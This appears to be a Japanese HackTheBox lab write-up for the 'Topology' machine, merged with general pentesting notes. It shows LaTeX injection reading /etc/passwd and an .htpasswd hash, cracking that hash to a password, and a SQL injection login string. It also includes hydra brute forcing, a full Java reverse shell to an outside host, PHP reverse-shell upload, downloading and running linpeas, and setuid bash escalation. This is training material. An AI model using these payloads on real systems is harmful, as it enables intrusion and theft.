# Machine - topology

　Step0：

　　ターゲットドメインの確定->paper.htb

　Step1：

　　サブドメインの列挙 -> office.paper, chat.office.paper
　　
　Step2：

　　エンドポイントの抽出

　Step3：

　　パラメータの抽出

　Step4：

　　スキャンの開始
　　
## port scan

SSHとHTTPが開いている。

```text
#script無し、全探索
┌──(kali㉿kali)-[~/htb/topology]
└─$ nmap  -Pn -p- --min-rate 5000 -oN nmap.txt topology.htb  
Starting Nmap 7.94 ( https://nmap.org ) at 2023-08-12 21:19 EDT
Nmap scan report for topology.htb (10.10.11.217)
Host is up (0.30s latency).
Not shown: 65411 filtered tcp ports (no-response), 122 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

# その後、ポート指定して、スクリプト検索
┌──(kali㉿kali)-[~/htb/topology]
└─$ nmap -sV -sC -Pn -p 22,80 --min-rate 5000 -oN nmap.txt topology.htb 
Starting Nmap 7.94 ( https://nmap.org ) at 2023-08-12 21:18 EDT
Nmap scan report for topology.htb (10.10.11.217)
Host is up (0.31s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 dc:bc:32:86:e8:e8:45:78:10:bc:2b:5d:bf:0f:55:c6 (RSA)
|   256 d9:f3:39:69:2c:6c:27:f1:a9:2d:50:6c:a7:9f:1c:33 (ECDSA)
|_  256 4c:a6:50:75:d0:93:4f:9c:4a:1b:89:0a:7a:27:08:d7 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Miskatonic University | Topology Group
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
UDP
$ sudo nmap -sU -top-ports 20 topology.htb
PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   closed        netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  closed        ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
```


## Access

サイトに行くと、大学のページで、LaTex Equation Generatorというサービスを公開していた。

http://latex.topology.htb/equation.php
サブドメインにlatexが付いているので、/etc/hostsに追加する。


## Enumulation


### サブドメイン探索

サブドメインがありそうなので、調べてみる。

dev.topology.htb, stats.topology.htb を見つけた。

```
┌──(kali㉿kali)-[~/htb/topology]
└─$ sudo wfuzz -w /home/kali/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -c -f wfuzz-output.txt -u "topology.htb" -H "HOST:FUZZ.topology.htb" --hc 301 --hh 6767  

=====================================================================
ID           Response   Lines    Word       Chars       Payload                                                                                                                                           
=====================================================================

000000019:   401        14 L     54 W       463 Ch      "dev - dev"    
000000061:   200        5 L      9 W        108 Ch      "stats - stats" 
```

画像が貼ってあるサイトだった。

Local file injection ( [[road-not-taken]] 参照)を狙えるかと思ったが、apacheのバージョンで脆弱性を調べても、なさそうだった。

また、wgetで色々な階層を試しても違った。
wget http://stats.topology.htb/files/../etc/passwd 

```php
<center>
	<p><img src="files/network.png" /></p>
	<p>---</p>
	<p><img src="files/load.png" /></p>
</center>

```

### ファイル探索

いくつか見つかったが、アクセス権限がなかったり、目ぼしいものは見つからず。

```text
┌──(kali㉿kali)-[~/htb/topology]
└─$ gobuster dir -u stats.topology.htb -w ~/SecLists/Discovery/Web-Content/common.txt   

/.hta                 (Status: 403) [Size: 283]
/.htpasswd            (Status: 403) [Size: 283]
/.htaccess            (Status: 403) [Size: 283]
/files                (Status: 301) [Size: 324] [--> http://stats.topology.htb/files/]
/index.html           (Status: 200) [Size: 108]
/javascript           (Status: 301) [Size: 329] [--> http://stats.topology.htb/javascript/]
```

## Foothold

### Latex injection

https://gitlab.com/pentest-tools/PayloadsAllTheThings/-/tree/master/LaTeX%20Injection

[このページで](http://latex.topology.htb/equation.php)Latex injectionが成立することがわかった。

数式モード($で囲う)と画像化できた。
いくつかのコマンドは制限がかかっていてエラーになるので、使えるコマンドを試行錯誤で探す必要があった。

```
$\lstinputlisting{/etc/passwd}$
```

vdaisley というアカウントがあることがわかった。

statsサブドメイン、devサブドメインがあること、
gobusterで.htpasswdがあることを元に、下記を試すとvdaisleyのパスワードハッシュが見れた。

```
$\lstinputlisting{/var/www/dev/.htpasswd}$

vdaisley:$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0
```

上記パスワードハッシュはAPR1-MD5とのこと。
```
The string is typically in the format: `$apr1$salt$hashed_password`

- `$apr1$`: This indicates the use of the APR1-MD5 hashing algorithm.
- `salt`: The salt value used for hashing.
- `hashed_password`: The result of hashing the password and salt.
```

john the ripperでハッシュフォーマットを調べてみると、"md5crypt"とのこと。
```
┌──(kali㉿kali)-[~/htb/topology]
└─$ cat id.txt   
vdaisley:$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0

┌──(kali㉿kali)-[~/htb/topology]
└─$ john --show=formats id.txt  
[{"lineNo":1,"login":"vdaisley","ciphertext":"$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0","rowFormats":[{"label":"md5crypt","prepareEqCiphertext":true,"canonHash":["$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0"]},{"label":"md5crypt-long","prepareEqCiphertext":true,"canonHash":["$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0"]}]}]

┌──(kali㉿kali)-[~/htb/topology]
└─$ john id.txt --wordlist=~/SecLists/Passwords/Leaked-Databases/rockyou-75.txt  --format=md5crypt  
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3])
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:00 DONE (2023-08-14 04:35) 0g/s 86994p/s 86994c/s 86994C/s 19591959..171183
Session completed. 
```

vdaisley　19591959　とのこと。







### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

### bashのセットUIDビット

```
chmod u+s /usr/bin/bash
```

-pオプションをつけることで、bashの所有者rootとしてログインできる。
```victim
sau@pc:~$ bash -p
bash-5.0# 
```